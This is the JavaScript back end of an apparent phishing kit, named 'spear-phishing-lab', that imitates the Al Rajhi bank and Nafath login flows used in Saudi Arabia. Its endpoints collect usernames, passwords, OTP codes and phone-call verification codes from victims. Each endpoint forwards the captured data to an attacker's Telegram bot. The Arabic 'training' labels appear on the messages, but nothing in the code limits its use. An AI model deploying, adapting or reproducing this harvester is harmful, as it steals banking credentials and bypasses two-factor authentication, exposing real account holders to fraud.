const express = require("express");
const cors = require("cors");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json({ limit: "10kb" }));
app.use(express.static(path.join(__dirname, "public")));

const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

async function sendTelegram(text) {
  if (!TELEGRAM_TOKEN || !TELEGRAM_CHAT_ID) {
    console.log("Telegram not configured. Message:", text);
    return;
  }
  try {
    const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text, parse_mode: "HTML" })
    });
    if (!res.ok) console.error("Telegram error:", await res.text());
  } catch (err) {
    console.error("Telegram fetch failed:", err.message);
  }
}

function escapeHtml(s) {
  return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.get("/api/health", (req, res) => {
  res.json({
    status: "ok",
    service: "spear-phishing-lab",
    telegramConfigured: !!(TELEGRAM_TOKEN && TELEGRAM_CHAT_ID)
  });
});

app.post("/api/login", async (req, res) => {
  const { username, password, timestamp } = req.body || {};
  if (typeof username !== "string" || typeof password !== "string" || username.length > 100 || password.length > 100) {
    return res.status(400).json({ status: "error", message: "بيانات غير صالحة" });
  }
  const text = [
    "🔑 <b>محاولة تسجيل دخول (تدريب)</b>",
    `• اسم المستخدم: <code>${escapeHtml(username)}</code>`,
    `• كلمة السر: <code>${escapeHtml(password)}</code>`,
    `• الوقت: ${new Date(timestamp || Date.now()).toLocaleString("ar-SA")}`
  ].join("\n");
  await sendTelegram(text);
  return res.json({ status: "ok" });
});

app.post("/api/otp", async (req, res) => {
  const { otp, timestamp } = req.body || {};
  if (typeof otp !== "string" || otp.length > 10) {
    return res.status(400).json({ status: "error", message: "رمز غير صالح" });
  }
  const text = [
    "🔐 <b>رمز OTP (تدريب)</b>",
    `• الرمز: <code>${escapeHtml(otp)}</code>`,
    `• الوقت: ${new Date(timestamp || Date.now()).toLocaleString("ar-SA")}`
  ].join("\n");
  await sendTelegram(text);
  return res.json({ status: "ok" });
});

app.post("/api/verify", async (req, res) => {
  const { method, timestamp } = req.body || {};
  const methods = { call: "مكالمة آلية", nafath: "تطبيق نفاذ", app: "تطبيق الراجحي" };
  const text = [
    "🛡️ <b>طريقة التوثيق (تدريب)</b>",
    `• الطريقة: ${methods[method] || method || "-"}`,
    `• الوقت: ${new Date(timestamp || Date.now()).toLocaleString("ar-SA")}`
  ].join("\n");
  await sendTelegram(text);
  return res.json({ status: "ok" });
});

app.post("/api/call", async (req, res) => {
  const { code, timestamp } = req.body || {};
  if (typeof code !== "string" || code.length > 10) {
    return res.status(400).json({ status: "error", message: "رمز غير صالح" });
  }
  const text = [
    "📞 <b>رمز المكالمة (تدريب)</b>",
    `• الرمز: <code>${escapeHtml(code)}</code>`,
    `• الوقت: ${new Date(timestamp || Date.now()).toLocaleString("ar-SA")}`
  ].join("\n");
  await sendTelegram(text);
  return res.json({ status: "ok" });
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
